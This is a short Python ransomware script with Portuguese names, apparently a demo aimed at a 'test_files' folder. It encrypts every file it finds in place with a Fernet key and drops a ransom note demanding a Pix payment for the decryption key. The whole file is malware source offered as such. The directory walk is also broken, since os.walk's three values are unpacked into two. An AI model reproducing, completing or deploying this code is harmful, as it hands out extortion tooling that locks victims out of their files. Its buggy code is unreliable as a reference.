from cryptography.fernet import Fernet
import os 

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key" , "wb") as chave_file: 
        chave_file.write(chave)


def carregar_chave():
    return open("chave.key", "rb").read()


def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptografados= f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptografados)

def criar_mensagem_deresgate():
    with open("leia isto.txt", "w") as file:
        file.write("Seus arquivos foram criptografados!")
        file.write("Envie um pix pra esta chave: 1234567890")
        file.write("Após o pagamento, enviaremos a chave de descriptografia.")


def encontrar_arquivos(diretorio):
    lista = []
    for raiz, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_deresgate()

if __name__ == "__main__":
    main()
    


